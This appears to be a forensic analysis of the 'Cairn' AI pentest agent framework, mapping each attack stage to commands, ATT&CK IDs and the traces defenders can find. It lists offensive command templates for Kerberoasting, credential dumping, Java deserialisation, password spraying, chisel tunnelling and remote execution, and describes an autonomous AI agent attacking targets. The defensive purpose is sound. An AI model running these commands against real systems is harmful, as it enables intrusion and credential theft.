# Cairn stages

Stage-by-stage account of what the Cairn framework directs a worker to do on and against
targets. Read from `oritera/Cairn` at commit `8e7e0ea`
(`https://github.com/oritera/Cairn`), as data; nothing in it was run.
`trace-back.md` is the document to open first. Cairn's prompts are domain-generic: they
do not prescribe specific techniques or tools. The stages below are reconstructed from
the container's installed tooling, the AGENTS.md instructions, the PoC and knowledge
repositories, and the framework's design for multi-step search.

Cairn differs from ARTEX in that it prescribes no stage ordering in code or prompts. The Reason
task proposes intents; each intent is a free-form exploration direction. The model decides which
techniques to apply. The stages below reflect the capabilities the container provides and the
instructions the AGENTS.md gives.

## 1. Discovery / Reconnaissance

| Goal | What the result feeds | Technique | Tool and arguments | What is left on the target host | Where an investigator finds it | ATT&CK |
| ---- | -------------------- | --------- | ------------------ | ------------------------------ | ------------------------------ | ------ |
| Identify open ports and services | Exploitation intent selection | Port scanning | `nmap -sV -sC <target>` or `nmap -sS -p- <target>` | SYN packets, service probes; Nmap NSE HTTP scripts use user agent `Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)` (**read in source**: `nmap/nmap`, `nselib/http.lua`) | Web server access logs (Nmap NSE HTTP requests); firewall/IDS logs (SYN scan patterns); Sysmon Event 3 / auditd | T1046 |
| Fast port discovery | Feed to deeper Nmap scan | Port scanning | `naabu -host <target> -p - -silent` | SYN/connect packets on all ports | Firewall logs, netflow | T1046 |
| Discover web directories | Identify hidden endpoints | Directory brute-force | `ffuf -u http://<target>/FUZZ -w <wordlist>` or `dirsearch -u http://<target>` | HTTP requests to many paths; ffuf default user agent `Fuzz Faster U Fool v<version>` (**read in source**: `ffuf/ffuf`, `pkg/runner/simple.go`); dirsearch default `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.88 Safari/537.36` (**read in source**: `maurosoria/dirsearch`, `lib/core/settings.py`) | Web server access logs (mass 404/403 responses with sequential paths) | T1595.003 |
| Web server fingerprint | Identify technologies | Web scanning | `nikto -h http://<target>` | HTTP requests with Nikto test patterns; nikto selects the first entry from its `db_useragents` database, a realistic Chrome user agent (**read in source**: `sullo/nikto`, `program/databases/db_useragents` and `program/plugins/nikto_headers.plugin`) | Web server access logs | T1595.002 |
| Crawl web application | Map attack surface | Web crawling | `katana -u http://<target> -d 3 -jc` | HTTP requests following links and JavaScript; default user agent `Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.0.0 Safari/537.36` (**read in source**: `projectdiscovery/katana`, `pkg/utils/utils.go`) | Web server access logs | T1595.003 |
| Automated vulnerability scan | Identify specific CVEs | Template scanning | `nuclei -u http://<target> -t /home/kali/.local/nuclei-templates/` | HTTP requests matching nuclei template patterns; nuclei picks a random real browser user agent from the `projectdiscovery/useragent` package (**read in source**: `projectdiscovery/nuclei`, `pkg/protocols/http/build_request.go`) | Web server access logs (template-specific request patterns) | T1595.002 |
| XSS detection | Identify injection points | XSS scanning | `dalfox url http://<target>/param?q=test` | HTTP requests with XSS payloads in parameters; default user agent `Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:75.0) Gecko/20100101 Firefox/75.0` (**read in source**: `hahwul/dalfox`, `internal/optimization/optimization.go`, branch `v2`) | Web server access logs (reflected XSS test patterns in query strings) | T1189 |
| Enumerate SMB shares | Lateral movement targets | SMB enumeration | `enum4linux-ng -A <target>` or `netexec smb <target> --shares` | SMB session setup, tree connect, enumeration RPCs | Windows Security Event Log (4624, 4625), SMB server logs | T1135 |
| Kerberos user enumeration | Credential targets | User enumeration | `kerbrute userenum --dc <dc> -d <domain> <userlist>` | AS-REQ packets for each username | Domain controller Security Event Log (4768), network captures | T1087.002 |
| Cloud reconnaissance | Cloud attack surface | Cloud enumeration | `cloudfox aws --profile <profile>` or `awscli` / `tccli` / `aliyun` commands | CloudTrail / Cloud Audit Log entries | CloudTrail logs, Tencent Cloud audit logs | T1580 |

## 2. Initial access / Exploitation

| Goal | What the result feeds | Technique | Tool and arguments | What is left on the target host | Where an investigator finds it | ATT&CK |
| ---- | -------------------- | --------- | ------------------ | ------------------------------ | ------------------------------ | ------ |
| Exploit known CVE | Shell or data access | CVE exploitation | PoCs from `/home/kali/pocs/` (CVE-PoC, exphub, Awesome-POC, 2023Hvv_, vulhub); nuclei with exploit templates | Depends on CVE: web shell, reverse shell connection, modified application state | Application logs, web server logs, process creation logs, network connections | T1190 |
| Java deserialisation | Remote code execution | Deserialisation | `java -jar /home/kali/tools/ysoserial.jar <gadget> '<command>'` | Serialised Java object in HTTP request body (typically `Content-Type: application/x-java-serialized-object` or in parameters); spawned process | Web server access logs (POST with binary body), process creation events | T1190 |
| JDWP exploitation | Remote code execution | Debug protocol | `python3 /home/kali/tools/jdwp-shellifier/jdwp-shellifier.py -t <target> -p <port> --cmd '<command>'` | JDWP handshake (`JDWP-Handshake` bytes), debug commands over TCP | Network captures on JDWP port (default 5005, 8000, 8787), process creation | T1203 |
| JWT manipulation | Authentication bypass | Token forgery | `python3 /home/kali/tools/jwt_tool/jwt_tool.py <token> -X a` (various attack modes) | Modified JWT tokens in subsequent requests | Application logs (JWT validation failures, unexpected claims) | T1078 |
| Web application exploit | Data or shell | SQL injection, file upload, SSRF, template injection | Various: `sqlmap`, curl with crafted payloads, Playwright for browser-based exploits | Injection payloads in web server logs, uploaded files, modified database entries | Web server access logs, application error logs, file system (uploaded shells) | T1190 |
| Headless browser exploitation | JavaScript-heavy targets | Browser automation | `playwright-cli` / Playwright MCP browser (Chromium) | HTTP requests from Chromium user agent, JavaScript execution | Web server access logs (Chromium user agent string), application logs | T1189 |
| AD/Kerberos attacks | Domain access | Coercion, relay | `coercer coerce -u <user> -p <pass> -d <domain> -t <target> -l <listener>` / `bloodyad` | NTLM authentication attempts, coercion callbacks (PetitPotam, PrinterBug, etc.) | Domain controller Security Event Log (4624, 4625), network captures | T1187 |

## 3. Credential access

| Goal | What the result feeds | Technique | Tool and arguments | What is left on the target host | Where an investigator finds it | ATT&CK |
| ---- | -------------------- | --------- | ------------------ | ------------------------------ | ------------------------------ | ------ |
| Brute-force credentials | Authenticated access | Password spraying | `hydra -L <users> -P <passwords> <target> <service>` or `netexec smb <target> -u <users> -p <passwords>` | Failed/successful authentication attempts | Security Event Log (4625/4624), authentication logs, SSH logs `/var/log/auth.log` | T1110.003 |
| Kerberoasting | Service account hashes | Ticket request | `impacket-GetUserSPNs <domain>/<user>:<pass> -dc-ip <dc> -request` | TGS-REQ for SPNs | Domain controller Security Event Log (4769 with encryption type 0x17) | T1558.003 |
| AS-REP roasting | User hashes | Pre-auth abuse | `impacket-GetNPUsers <domain>/ -usersfile <users> -dc-ip <dc> -format hashcat` | AS-REQ without pre-authentication | Domain controller Security Event Log (4768 with result 0x0 for accounts without pre-auth) | T1558.004 |
| Dump credentials | Lateral movement | Credential dumping | Impacket tools (`impacket-secretsdump`), various other Kali tools | Registry hive access, LSASS access, DCSync replication requests | Security Event Log (4662 for DCSync, 4688 for process creation), Sysmon | T1003 |
| Extract secrets from cloud | Cloud lateral movement | Cloud credential access | `awscli` / `tccli` / `aliyun` commands to read secrets | CloudTrail / audit log entries for secret access | CloudTrail (GetSecretValue, GetParameter), cloud audit logs | T1552.005 |

## 4. Privilege escalation

| Goal | What the result feeds | Technique | Tool and arguments | What is left on the target host | Where an investigator finds it | ATT&CK |
| ---- | -------------------- | --------- | ------------------ | ------------------------------ | ------------------------------ | ------ |
| Domain admin | Full domain control | AD exploitation | `bloodyad` (various subcommands for AD object manipulation), Impacket tools | Modified AD objects, new group memberships, modified ACLs | Domain controller Security Event Log (4728, 4732, 5136), AD replication logs | T1484.001 |
| Local root/admin | Host control | Kernel/service exploits | PoCs from `/home/kali/pocs/`, pwntools for binary exploitation | Modified system files, new processes, privilege escalation artefacts | Process creation logs, file system changes, Sysmon | T1068 |

## 5. Lateral movement

| Goal | What the result feeds | Technique | Tool and arguments | What is left on the target host | Where an investigator finds it | ATT&CK |
| ---- | -------------------- | --------- | ------------------ | ------------------------------ | ------------------------------ | ------ |
| Pivot to internal networks | Reach deeper targets | Tunnelling | `chisel server --reverse --port <port>` (on attacker), `chisel client <attacker>:<port> R:socks` (on target); binaries at `/usr/share/chisel-common-binaries/` | chisel binary on target (if uploaded), persistent TCP connection to attacker, chisel process | Process list, network connections, file system (dropped binary), Sysmon Event 1/3 | T1572 |
| Route through proxy | Multi-hop access | Proxy chains | `proxychains <command>` with SOCKS proxy through chisel | Connections from target to deeper internal hosts | Network flow logs, proxy configuration files | T1090 |
| Move to other hosts | Expand access | Remote execution | `impacket-psexec`, `impacket-wmiexec`, `impacket-smbexec`, `netexec` with credentials, `sshpass -p <pass> ssh <user>@<host>` | Service creation (psexec), WMI events (wmiexec), SMB pipe activity, SSH logins | Windows Security Event Log (4624 type 3, 7045), SSH auth logs, Sysmon | T1021 |
| Move tools to other hosts | Enable further exploitation | Tool transfer | `scp`, `wget`/`curl` from attacker, SMB file copy | Transferred files on target | File system, Sysmon Event 11, web server access logs (on attacker) | T1570 |

## 6. Persistence

No specific persistence techniques are prescribed by Cairn's prompts or code. The AGENTS.md
instructs the worker about tmux sessions for maintaining long-running processes within the
container itself, not on targets. Any persistence the worker establishes on targets (scheduled
tasks, SSH keys, web shells, etc.) is the model's choice guided by the knowledge repositories
(PayloadsAllTheThings, InternalAllTheThings, HackTricks).

## 7. Collection and staging

| Goal | What the result feeds | Technique | Tool and arguments | What is left on the target host | Where an investigator finds it | ATT&CK |
| ---- | -------------------- | --------- | ------------------ | ------------------------------ | ------------------------------ | ------ |
| Gather flags/data | Prove goal achievement | File reads, database queries | Model-chosen: `cat`, `curl`, database clients, `pymongo`, application-specific commands | Read access events, query logs | Application logs, database query logs, auditd/Sysmon file access events | T1005 |

## 8. Exfiltration

Cairn exfiltrates results through the blackboard protocol: the worker writes findings as `fact`
descriptions in its JSON output, which the dispatcher sends to the Cairn Server via HTTP API.
No separate exfiltration channel is established from targets back to the framework. Data of
interest (flags, credentials, proof screenshots) is typically written to files in the workspace
(`/home/kali/workspace`) and referenced in the fact description. With `network_mode: "host"`,
the container can reach the Cairn Server directly.

For competition flag submission, the container has a skill that calls
`curl -X POST "http://${TSEC_SERVER_HOST}/api/submit"` with the flag
([source: `container/.agents/skills/tsec-actions/SKILL.md`]).

## 9. Clean-up

Cairn does not prescribe clean-up of target hosts. The dispatcher manages container lifecycle:
completed projects have their containers stopped or removed based on `completed_action`
([source: `dispatch.example.yaml:48`, `containers.py:93-119`]). The worker's traces on targets persist unless the model
independently decides to clean up.

## Not confirmed

- Kali Linux tool capabilities (Impacket, hydra, proxychains) are cited from general
  knowledge of Kali tools; their default behaviour was not read in their repositories.
- Persistence techniques on targets are not prescribed by Cairn's prompts or code; any
  persistence a worker establishes is the model's choice.

## Sources

| # | Source | Standing |
| - | ------ | -------- |
| 1 | `container/Dockerfile` at 8e7e0ea | read in source |
| 2 | `container/AGENTS.md` at 8e7e0ea | read in source |
| 3 | `container/.agents/skills/tsec-actions/SKILL.md` at 8e7e0ea | read in source |
| 4 | `dispatch.example.yaml` at 8e7e0ea | read in source |
| 5 | `nmap/nmap`, `nselib/http.lua` (Nmap NSE default user agent) | read in source |
| 6 | `projectdiscovery/nuclei`, `pkg/protocols/http/build_request.go` (nuclei user agent) | read in source |
| 7 | `ffuf/ffuf`, `pkg/runner/simple.go` (ffuf user agent) | read in source |
| 8 | `maurosoria/dirsearch`, `lib/core/settings.py` (dirsearch user agent) | read in source |
| 9 | `sullo/nikto`, `program/databases/db_useragents` and `program/plugins/nikto_headers.plugin` (nikto user agent) | read in source |
| 10 | `projectdiscovery/katana`, `pkg/utils/utils.go` (katana user agent) | read in source |
| 11 | `hahwul/dalfox`, `internal/optimization/optimization.go`, branch `v2` (dalfox user agent) | read in source |
| 12 | `cairn/src/cairn/dispatcher/tasks/common.py` | read in source |
| 13 | `cairn/src/cairn/dispatcher/prompts/default/*.md` | read in source |
| 14 | Kali Linux tool capabilities (Impacket, hydra, proxychains) | not confirmed (tool capabilities cited from general knowledge of Kali tools; default behaviour not read in their repositories) |
